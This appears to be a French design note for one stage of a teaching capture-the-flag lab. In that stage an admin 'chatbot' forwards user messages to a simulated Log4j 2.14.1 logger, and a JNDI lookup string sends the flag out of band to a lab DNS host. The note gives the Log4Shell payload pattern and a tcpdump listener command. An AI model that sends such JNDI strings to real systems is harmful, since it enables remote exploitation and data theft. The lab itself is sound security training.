# Épreuve 4 — Web admin + Log4Shell

## Contexte

Panneau admin Flask (`web-admin:80`, exposé sur 18180). Login JWT HS256
(clé partagée uniquement avec `crypto-oracle`, distincte du mot de passe MQTT).
Une fois admin :

- `/admin/chatbot` : interface de "chatbot de supervision" (façade).
  En interne, chaque message est **loggé** par un service Java utilisant
  **Log4j 2.14.1** (vulnérable à CVE-2021-44228).

## Chaîne

1. Login avec le JWT admin (épreuve 3).
2. POST un message au chatbot contenant une chaîne JNDI, par exemple
   `${jndi:dns://probe/dns-server}`.
3. `LogProcessor` détecte le schéma JNDI et sanitise `FLAG_EPREUVE4`.
4. Il envoie un datagramme UDP brut contenant le label et `OOB_HOST`
   (par défaut `dns-server`) au port 53.
5. Le joueur observe le payload sur `dns-server` et récupère la preuve OOB.

Cette chaîne est une simulation pédagogique : elle n'implémente pas un
serveur LDAP réel ni le chargement de classe distante.

## Pourquoi un "chatbot"

Le chatbot est une **façade narrative** pour justifier qu'un message
utilisateur finisse dans un logger d'entreprise. Pas besoin de LLM réel :
un endpoint qui accepte le message et le transmet au logger vulnérable suffit.
(Option bonus : brancher Ollama + llama3.2:3b derrière, mais **hors chemin
critique**.)

## Aide

- Le JWT est signé avec une clé privée partagée entre `crypto-oracle` et
  `web-admin`, distincte de `MQTT_PASSWORD` et non publiée sur MQTT.
- Écoute OOB : `tcpdump -ni any udp port 53` sur `dns-server`.
- Payload JNDI simulé : `${jndi:dns://probe/dns-server}`.
